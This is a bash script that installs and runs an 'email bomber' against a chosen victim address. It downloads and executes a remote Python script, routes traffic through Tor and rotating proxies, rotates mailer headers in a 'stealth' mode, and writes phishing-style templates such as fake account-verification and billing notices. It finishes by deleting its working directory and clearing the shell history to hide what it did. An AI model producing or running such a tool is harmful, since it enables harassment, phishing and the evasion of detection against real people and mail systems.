#!/bin/bash
# ========================================================
# ULTIMATE EMAIL BOMBER DEPLOYMENT SCRIPT
# AUTOMATED ONE-CLICK SETUP AND EXECUTION
# ========================================================

set -e  # Exit on any error

# Color codes for output
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
CYAN='\033[0;36m'
NC='\033[0m' # No Color

# Default configuration
TARGET_EMAIL=""
THREADS=5
COUNT=50
USE_TOR=true
DELAY=2.0
STEALTH_MODE=true
TEST_MODE=false
VERBOSE=false

# Parse command line arguments
while [[ $# -gt 0 ]]; do
    case $1 in
        --target|-t)
            TARGET_EMAIL="$2"
            shift 2
            ;;
        --threads|-j)
            THREADS="$2"
            shift 2
            ;;
        --count|-c)
            COUNT="$2"
            shift 2
            ;;
        --no-tor)
            USE_TOR=false
            shift
            ;;
        --delay|-d)
            DELAY="$2"
            shift 2
            ;;
        --no-stealth)
            STEALTH_MODE=false
            shift
            ;;
        --test-mode)
            TEST_MODE=true
            shift
            ;;
        --verbose|-v)
            VERBOSE=true
            shift
            ;;
        --help|-h)
            echo "Usage: $0 [OPTIONS]"
            echo "Options:"
            echo "  -t, --target EMAIL    Target email address"
            echo "  -j, --threads NUM     Number of threads (default: 5)"
            echo "  -c, --count NUM       Total emails to send (default: 50)"
            echo "  -d, --delay SEC       Delay between emails (default: 2.0)"
            echo "      --no-tor          Disable Tor routing"
            echo "      --no-stealth      Disable stealth mode"
            echo "      --test-mode       Test mode (safe settings)"
            echo "  -v, --verbose         Verbose output"
            echo "  -h, --help            Show this help"
            exit 0
            ;;
        *)
            echo "Unknown option: $1"
            exit 1
            ;;
    esac
done

# Validation
if [[ -z "$TARGET_EMAIL" ]]; then
    echo -e "${RED}Error: Target email is required!${NC}"
    echo "Use: $0 --target victim@example.com"
    exit 1
fi

if [[ "$TEST_MODE" == true ]]; then
    echo -e "${YELLOW}⚠️  TEST MODE ENABLED - Using safe settings${NC}"
    THREADS=2
    COUNT=5
    DELAY=5.0
fi

# Print configuration
echo -e "${CYAN}⚡ EMAIL BOMBER DEPLOYMENT CONFIGURATION${NC}"
echo -e "${BLUE}=============================================${NC}"
echo -e "${GREEN}🎯 Target:${NC} $TARGET_EMAIL"
echo -e "${GREEN}🧵 Threads:${NC} $THREADS"
echo -e "${GREEN}📧 Emails:${NC} $COUNT"
echo -e "${GREEN}🌐 Tor:${NC} $USE_TOR"
echo -e "${GREEN}⏱️  Delay:${NC} $DELAY seconds"
echo -e "${GREEN}🕵️  Stealth:${NC} $STEALTH_MODE"
echo -e "${GREEN}🧪 Test Mode:${NC} $TEST_MODE"
echo -e "${BLUE}=============================================${NC}"

# Function for verbose logging
log() {
    if [[ "$VERBOSE" == true ]]; then
        echo -e "${YELLOW}[LOG]${NC} $1"
    fi
}

# Function for error handling
error() {
    echo -e "${RED}[ERROR]${NC} $1"
    exit 1
}

# Function to check if command exists
command_exists() {
    command -v "$1" >/dev/null 2>&1
}

# ==================== INSTALLATION PHASE ====================

echo -e "${GREEN}🚀 Starting installation phase...${NC}"

# Update system packages
echo -e "${CYAN}🔄 Updating system packages...${NC}"
if command_exists apt-get; then
    sudo apt-get update -y && sudo apt-get upgrade -y
elif command_exists yum; then
    sudo yum update -y
elif command_exists dnf; then
    sudo dnf update -y
elif command_exists pacman; then
    sudo pacman -Syu --noconfirm
fi

# Install system dependencies
echo -e "${CYAN}📦 Installing system dependencies...${NC}"
if command_exists apt-get; then
    sudo apt-get install -y python3 python3-pip python3-venv curl wget git tor
elif command_exists yum; then
    sudo yum install -y python3 python3-pip curl wget git tor
elif command_exists dnf; then
    sudo dnf install -y python3 python3-pip curl wget git tor
elif command_exists pacman; then
    sudo pacman -S --noconfirm python python-pip curl wget git tor
fi

# Create project directory
PROJECT_DIR="/tmp/email-bomber-$(date +%s)"
mkdir -p "$PROJECT_DIR"
cd "$PROJECT_DIR"
log "Created project directory: $PROJECT_DIR"

# Setup Python virtual environment
echo -e "${CYAN}🐍 Setting up Python virtual environment...${NC}"
python3 -m venv bomber-env
source bomber-env/bin/activate
log "Python virtual environment activated"

# Install Python packages
echo -e "${CYAN}📦 Installing Python dependencies...${NC}"
pip install --upgrade pip
pip install requests fake-useragent dnspython aiosmtplib pysocks
log "Python dependencies installed"

# ==================== CONFIGURATION PHASE ====================

echo -e "${GREEN}⚙️  Starting configuration phase...${NC}"

# Create directory structure
mkdir -p templates config logs backups
log "Created directory structure"

# Download main bomber script
echo -e "${CYAN}📥 Downloading main script...${NC}"
curl -sSLO "https://raw.githubusercontent.com/your-repo/email-bomber/main/email_bomber.py"
chmod +x email_bomber.py
log "Main script downloaded and made executable"

# Create configuration files
echo -e "${CYAN}📝 Creating configuration files...${NC}"

# Create proxies.txt
cat > proxies.txt << 'EOF'
# Email Bomber Proxy List
# Format: protocol://user:pass@host:port

# Free HTTP proxies (rotating)
http://proxy1.example.com:8080
http://proxy2.example.com:3128
http://proxy3.example.com:80

# Free SOCKS proxies
socks5://socks-proxy1.com:1080
socks4://socks-proxy2.com:1080

# Premium proxies (replace with your own)
# socks5://user:pass@premium-proxy.com:1080
# http://user:pass@elite-proxy.com:8080
EOF
log "Created proxies.txt"

# Create email templates
mkdir -p templates
cat > templates/business_emails.txt << 'EOF'
Subject: Urgent: Account Verification Required
Body: Dear User,\n\nWe detected unusual activity on your account. Please verify your identity immediately to avoid suspension.\n\nVerification Link: https://security.example.com/verify\n\nBest regards,\nSecurity Team
---
Subject: Important: Billing Statement Available  
Body: Hello,\n\nYour monthly billing statement is now available for review. Amount due: ${{random_amount}}.\n\nDue Date: {{next_week}}\n\nView Statement: https://billing.example.com/statement\n\nAccounting Department
---
Subject: Security Alert: Suspicious Login Attempt
Body: Warning,\n\nWe detected a login attempt from unrecognized device.\n\nIf this was not you, secure your account immediately.\n\nSecurity Team
EOF
log "Created email templates"

# Create headers configuration
cat > config/headers.json << 'EOF'
{
  "mailers": ["Outlook 2019", "Thunderbird", "Apple Mail", "Windows Live Mail", "Postbox", "The Bat!"],
  "priorities": ["1", "3", "5", "High", "Normal", "Low", "Urgent"],
  "languages": ["en-US", "en-GB", "fr-FR", "de-DE", "es-ES", "pt-BR"],
  "user_agents": [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 14_0 like Mac OS X) AppleWebKit/605.1.15"
  ]
}
EOF
log "Created headers configuration"

# Start Tor service if enabled
if [[ "$USE_TOR" == true ]]; then
    echo -e "${CYAN}🌐 Starting Tor service...${NC}"
    if command_exists systemctl; then
        sudo systemctl start tor
    else
        tor &
        TOR_PID=$!
    fi
    sleep 3  # Wait for Tor to start
    log "Tor service started"
fi

# ==================== EXECUTION PHASE ====================

echo -e "${GREEN}🚀 Starting execution phase...${NC}"

# Build command arguments
CMD_ARGS=("--target" "$TARGET_EMAIL" "--threads" "$THREADS" "--count" "$COUNT")

if [[ "$USE_TOR" == true ]]; then
    CMD_ARGS+=("--tor")
fi

if [[ "$STEALTH_MODE" == true ]]; then
    CMD_ARGS+=("--stealth")
fi

if [[ "$VERBOSE" == true ]]; then
    CMD_ARGS+=("--verbose")
fi

CMD_ARGS+=("--delay" "$DELAY")

# Execute the bomber
echo -e "${CYAN}🎯 Executing email bomber...${NC}"
log "Command: python email_bomber.py ${CMD_ARGS[*]}"

if python email_bomber.py "${CMD_ARGS[@]}"; then
    echo -e "${GREEN}✅ Execution completed successfully!${NC}"
else
    error "Execution failed with exit code $?"
fi

# ==================== CLEANUP PHASE ====================

echo -e "${GREEN}🧹 Starting cleanup phase...${NC}"

# Save logs if requested
if [[ "$VERBOSE" == true ]]; then
    echo -e "${CYAN}💾 Saving logs...${NC}"
    tar -czf "email-bomber-logs-$(date +%Y%m%d-%H%M%S).tar.gz" logs/
    log "Logs saved to archive"
fi

# Stop Tor service
if [[ "$USE_TOR" == true ]] && [[ -n "$TOR_PID" ]]; then
    kill "$TOR_PID" 2>/dev/null || true
    log "Tor service stopped"
fi

# Cleanup project directory
echo -e "${CYAN}🧼 Cleaning up temporary files...${NC}"
cd ~
rm -rf "$PROJECT_DIR"
log "Project directory removed: $PROJECT_DIR"

# Clear command history
echo -e "${CYAN}📝 Clearing command history...${NC}"
history -c
if [[ -f ~/.bash_history ]]; then
    > ~/.bash_history
fi
log "Command history cleared"

echo -e "${GREEN}✨ Deployment complete! All operations finished successfully.${NC}"
echo -e "${CYAN}📊 Summary:${NC}"
echo -e "  🎯 Target: $TARGET_EMAIL"
echo -e "  📧 Emails sent: $COUNT"
echo -e "  🧵 Threads used: $THREADS"
echo -e "  🌐 Tor enabled: $USE_TOR"
echo -e "  🕵️  Stealth mode: $STEALTH_MODE"
echo -e "${BLUE}=============================================${NC}"
echo -e "${GREEN}🚀 Mission accomplished!${NC}"

exit 0
